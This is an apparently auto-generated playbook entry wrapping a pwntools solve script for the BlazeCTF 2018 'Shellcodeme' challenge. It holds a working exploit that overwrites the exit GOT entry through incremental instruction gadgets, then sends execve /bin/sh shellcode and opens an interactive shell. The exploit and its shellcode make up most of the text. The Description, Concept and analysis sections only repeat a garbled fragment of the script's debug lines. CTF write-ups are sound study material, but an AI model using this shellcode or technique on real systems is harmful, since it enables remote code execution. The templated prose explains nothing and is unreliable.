# Shellcodeme

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C46E978C8359B2C`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/blazectf-2018/Shellcodeme/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/Shellcodeme/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

r = process("./shellcodeme") gdb.attach(r, ''' break *0x40072d ''')

## Concept

r = process("./shellcodeme") gdb.attach(r, ''' break *0x40072d ''')

## Objective

Use the documented Shellcodeme script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Shellcodeme
- miscellaneous

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

r = process("./shellcodeme") gdb.attach(r, ''' break *0x40072d ''')

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Shellcodeme

Run the documented Shellcodeme script with challenge-specific values.

```python
from pwn import *
 
#r = process("./shellcodeme")
r = remote("shellcodeme.420blaze.in", 420)
#gdb.attach(r, '''
#break *0x40072d
#''')
exitgot = 0x601018
r12initial = 0x400740
movr14r12 = "\x4d\x89\xe6"
jmpback = "\x49\x81\xc4\x5b\xff\xff\xff"
jmpr12 = "\x41\xff\xe4"
subr12e0 = "\x49\x83\xec\xe0"
ret = jmpback + jmpr12
print r.recvuntil("?")
 
r.sendline(jmpback + jmpr12)
 
print r.recvuntil("?")
r.sendline(movr14r12 + jmpr12)
 
 
for i in range((exitgot - 0x40069b) / 0xffff):
    r.recvuntil("?")
    r.sendline("\x49\x81\xc6\xff\xff\x00\x00" + jmpr12)
for i in range(9):
    r.recvuntil("?")
    r.sendline("\x49\x81\xc6\xff\x00\x00\x00" + jmpr12)
 
for i in range(166):
    r.recvuntil("?")
    r.sendline("\x49\xff\xc6" + jmpr12)
#gdb,attach(r, '''break *0x40072d''')
print r.recvuntil("?")
r.sendline("\x4d\x89\xe7" + jmpr12)
 
for i in range(0x40072d - 0x40069b):
    r.recvuntil("?")
    r.sendline("\x49\xff\xc7" + jmpr12)
 
#gdb.attach(r, '''break *0x40072d''')
 
print r.recvuntil("?")
r.sendline("\x4d\x89\x3e" + jmpr12)
#gdb.attach(r)
 
print r.recvuntil("?")
shellcode = "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"
r.sendline(shellcode)  
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/blazectf-2018/Shellcodeme/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/Shellcodeme/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
